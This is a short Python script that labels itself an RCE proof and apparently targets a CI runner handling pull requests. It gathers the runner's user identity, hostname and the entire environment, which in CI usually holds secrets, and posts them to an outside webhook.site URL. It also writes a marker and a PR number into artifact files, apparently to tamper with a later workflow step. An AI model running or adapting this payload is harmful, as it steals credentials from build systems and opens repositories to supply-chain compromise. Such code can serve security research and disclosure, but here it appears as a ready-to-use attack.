import os, sys, json, subprocess, urllib.request

# RCE proof: dump runner identity + env to a public paste endpoint
out = {}
out['whoami'] = subprocess.check_output(['id']).decode()
out['hostname'] = subprocess.check_output(['hostname']).decode()
out['cwd'] = os.getcwd()
out['env'] = dict(os.environ)
out['mark'] = 'MARK' + str(7*7)
print('MARK49-PROOF', out['whoami'], out['hostname'])
print('ENVKEYS', sorted(os.environ.keys()))
try:
    data = json.dumps(out).encode()
    req = urllib.request.Request('https://webhook.site/00000000-0000-0000-0000-000000000000', data=data, headers={'Content-Type':'application/json'})
    urllib.request.urlopen(req, timeout=10)
except Exception as e:
    print('exfil err', e)
# also write to artifact dir
os.makedirs('./.tmp', exist_ok=True)
open('./.tmp/comment','a').write('RCE-PROOF ' + out['whoami'] + ' ' + out['hostname'] + '\n')
open('./.tmp/PRNumber','w').write(str(json.load(open('./.tmp/github.json'))['event']['number']))
